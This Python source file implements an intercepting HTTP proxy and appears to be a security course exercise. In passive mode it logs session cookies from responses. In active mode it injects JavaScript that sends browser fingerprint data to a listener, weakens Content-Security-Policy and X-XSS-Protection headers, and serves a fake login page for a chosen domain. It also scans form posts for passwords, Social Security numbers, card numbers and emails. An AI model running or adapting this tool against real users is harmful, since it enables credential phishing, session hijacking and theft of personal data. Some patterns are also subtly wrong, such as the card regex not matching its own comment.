import socket
import sys
import re
from urllib.parse import urlparse, parse_qs, quote

# Files for logging sensitive info
PASSIVE_LOG_FILE = "info_1.txt"
ACTIVE_LOG_FILE = "info_2.txt"
PHISHING_TARGET_DOMAIN = "example.com"  # Target domain for phishing

EMAIL_RE = r'[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+'
PASSWORD_RE = r'.{6,}'  # Matches passwords with at least 6 characters (adjust as needed)
SSN_RE = r'\b\d{3}-\d{2}-\d{4}\b'
PHONE_RE = r'\b\d{3}-\d{3}-\d{4}\b'
CREDIT_CARD_RE = r'\b\d{12}\b'  # Matches credit card pattern like 1234-5678-9876-5432
ZIP_RE = r'\b\d{5}(?:-\d{4})?\b'  # Matches 5-digit or ZIP+4 codes
BIRTHDAY_RE = r'\b\d{2}[-/]\d{2}[-/]\d{4}\b'  # Matches formats like MM/DD/YYYY, DD-MM-YYYY, YYYY/MM/DD
# Regex to detect 'Set-Cookie' headers in response
COOKIE_RE = r'Set-Cookie: ([^;]+);'

# Fields to capture directly without specific patterns
CAPTURE_FIELDS = {"firstname", "lastname", "address", "city", "state", "credit-card"}



def parse_arguments():
    if len(sys.argv) < 4:
        print("Usage: python proxy.py -m [active/passive] listening_ip listening_port")
        sys.exit(1)
    mode = sys.argv[2]
    ip = sys.argv[3]
    port = int(sys.argv[4])
    return mode, ip, port

def log_to_file(data, mode):
    log_file = ACTIVE_LOG_FILE if mode == "active" else PASSIVE_LOG_FILE
    with open(log_file, "a") as file:
        for item in data:
            file.write(item + "\n")


def inject_javascript(response, proxy_ip):
    # print("hi")
    print(proxy_ip)
    js_code =  f"""
    <script>
        fetch('http://127.0.0.1:8081/?user-agent=' + encodeURIComponent(navigator.userAgent) + 
        '&screen=' + encodeURIComponent(screen.width + 'x' + screen.height) + 
        '&lang=' + encodeURIComponent(navigator.language));
    </script>
    """

    
    return response.replace("</body>", js_code + "</body>")


def create_phishing_page():
    # print('hi')
    return """HTTP/1.1 200 OK
Content-Type: text/html

<html>
    <body>
        <h1>Login</h1>
        <form method="POST" action="/login">
            <label for="username">Username:</label><br>
            <input type="text" id="username" name="username"><br>
            <label for="password">Password:</label><br>
            <input type="password" id="password" name="password"><br><br>
            <input type="submit" value="Login">
        </form>
    </body>
</html>
"""

def detect_cookies(response_text):
    """
    Detect 'Set-Cookie' headers in response text and log them.
    """
    cookies_found = []

    # Find all occurrences of Set-Cookie headers in response_text
    cookies = re.findall(COOKIE_RE, response_text)
    for cookie in cookies:
        cookies_found.append(f"Cookie found: {cookie}")

    return cookies_found

def modify_request_headers(request):
    # Add Cache-Control headers to avoid 304 Not Modified responses
    request = re.sub(r"(Connection:.*\r\n)", r"\1Cache-Control: no-cache\r\n", request)


    return request
def modify_response_text(response_text):
    response_text = re.sub(r"(X-XSS-Protection:.*\r\n)", "", response_text)
    new_csp = "Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline';"

    # Use re.sub() to replace the existing CSP header with the new one
    response_text= re.sub(r"(Content-Security-Policy:.*\r\n)", new_csp + "\r\n", response_text)
    body_start = response_text.find("<html>")
    body_end =response_text.find("</html>") + len("</html>")
    body = response_text[body_start:body_end]
    new_content_length = len(body)
    print(new_content_length)    
    # Update the Content-Length header in the response
    response_text = re.sub(r"(Content-Length: \d+)", f"Content-Length: {new_content_length}", response_text)

    return response_text




def forward_request(client_socket, mode, proxy_ip):
    try:
        # initial request from the client
        request = client_socket.recv(4096).decode('utf-8', errors='ignore')
        
        # Extracting the first line (method, URL, and HTTP version)
        first_line = request.splitlines()[0]
        method, url, http_version = first_line.split(' ', 2)

        # Determine the webserver and port from the URL
        parsed_url = urlparse(url)
        webserver = parsed_url.hostname
        port = parsed_url.port if parsed_url.port else 80

        if webserver == PHISHING_TARGET_DOMAIN:
            print(f"Detected phishing target: {PHISHING_TARGET_DOMAIN}. Serving phishing page.")
            phishing_page = create_phishing_page()
            client_socket.sendall(phishing_page.encode('utf-8'))
            return 

        # Checking if this is the JavaScript-generated GET request
        if method == "GET" : #and parsed_url.path == "/":
            print('chekcing js')
            query_params = parse_qs(parsed_url.query)
            print('query_params', query_params, 'parsed_url', parsed_url)
            user_agent = query_params.get('user-agent', [''])[0]
            screen = query_params.get('screen', [''])[0]
            lang = query_params.get('lang', [''])[0]

            # Log the captured information
            if user_agent or screen or lang:
                print("JavaScript GET request detected!")
                print(f"User-Agent: {user_agent}")
                print(f"Screen Resolution: {screen}")
                print(f"Language: {lang}")

                # Log to file
                log_data = f"User-Agent: {user_agent}\nScreen Resolution: {screen}\nLanguage: {lang}\n\n"
                print(f"Log data prepared: {log_data}")  # Debug print
                log_to_file([log_data], mode)

            # return  
        
        #  main request handling
        webserver = parsed_url.hostname
        port = parsed_url.port if parsed_url.port else 80  # Default to port 80 if not specified
        

        if method == "CONNECT":
            hostname_port = url.split(":")
            webserver = hostname_port[0] if len(hostname_port) > 0 else None
            port = int(hostname_port[1]) if len(hostname_port) > 1 else 443  # Default HTTPS port

        print(f"Method: {method}, URL: {url}, Webserver: {webserver}, Port: {port}")

        if mode == "active":
            print("Active mode activated.")
            # Connect to the web server and forward the client's request
            request = modify_request_headers(request)
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_socket:
                server_socket.connect((webserver, port))
                server_socket.sendall(request.encode('utf-8'))

                response_data = b""
                while True:
                    # Receive the response from the server
                    response_chunk = server_socket.recv(4096)
                    if not response_chunk:
                        break
                    response_data += response_chunk

                # Decode response for processing
                response_text = response_data.decode('utf-8', errors='ignore')
                
                # Checking if the response is HTML and inject JavaScript if it is
                # print('response_text',response_text)
                if "Content-Type: text/html" in response_text:
                    print("Injecting JavaScript into HTML response.") 
                    response_text = inject_javascript(response_text, proxy_ip)
                    response_text = modify_response_text(response_text)
                    print("Injected HTML:", response_text)
                    response_data = response_text.encode('utf-8')

                # Send the modified response back to the client
                client_socket.sendall(response_data)

            return

        # Passive Mode: Log cookies only
        elif mode == "passive":
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_socket:
                server_socket.connect((webserver, port))
                server_socket.sendall(request.encode('utf-8'))

                while True:
                    response = server_socket.recv(4096)
                    if not response:
                        break
                    
                    response_text = response.decode('utf-8', errors='ignore')
                    
                    # Detect and log cookies
                    cookies = detect_cookies(response_text)
                    if cookies:
                        log_to_file(cookies, mode)

                    # Forward the response to the client without modifications
                    client_socket.sendall(response)

    except Exception as e:
        print(f"Unexpected error occurred: {e}")
    finally:
        client_socket.close()



def capture_post_data(body):
    form_data = {}
    if body:
        params = body.split("&")
        for param in params:
            key, value = param.split("=")
            form_data[key] = value
        print(f"Captured POST data: {form_data}")
    return form_data

def detect_data(form_data):
    sensitive_data = []
    if isinstance(form_data, str):
        form_data = parse_form_data(form_data)
    print('values',form_data.values())
    for key, value in form_data.items():
        value = value.replace("%40", "@")
        value = value.replace("+", " ")

        # Detect email
        if re.search(EMAIL_RE, value):
            sensitive_data.append(f"Email found: {value}")

        # Detect password
        elif "password" in key.lower() and re.match(PASSWORD_RE, value):
            sensitive_data.append(f"Password found: {value}")

        # Detect SSN
        elif re.search(SSN_RE, value):
            sensitive_data.append(f"SSN found: {value}")

        # Detect phone number
        elif re.search(PHONE_RE, value):
            sensitive_data.append(f"Phone number found: {value}")

        # Detect credit card
        elif re.search(CREDIT_CARD_RE, value):
            sensitive_data.append(f"Credit card found: {value}")

        # Detect ZIP code
        elif re.search(ZIP_RE, value):
            sensitive_data.append(f"ZIP code found: {value}")

        # Directly capture other specified fields
        elif key.lower() in CAPTURE_FIELDS:
            sensitive_data.append(f"{key.capitalize()} found: {value}")

        # Log all fields as general data (remove or adjust this as needed)
        else:
            sensitive_data.append(f"{key.capitalize()} found: {value}")

    return sensitive_data

def parse_form_data(response_data):
    try:
        parsed_data = parse_qs(response_data)
        form_data = {key: value[0] for key, value in parsed_data.items()}
        return form_data
    except Exception as e:
        print(f"Error parsing response data: {e}")
        return {}

def start_proxy(mode, listening_ip, listening_port):
    proxy_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    proxy_socket.bind((listening_ip, listening_port))
    proxy_socket.listen(5)
    print(f"Proxy is listening on {listening_ip}:{listening_port} in {mode} mode.")
    
    try:
        while True:
            client_socket, address = proxy_socket.accept()
            print(f"Accepted connection from {address}")
            forward_request(client_socket, mode, listening_ip)
    except KeyboardInterrupt:
        print("\nProxy shutting down.")
    finally:
        proxy_socket.close()

if __name__ == "__main__":
    mode, listening_ip, listening_port = parse_arguments()
    start_proxy(mode, listening_ip, listening_port)
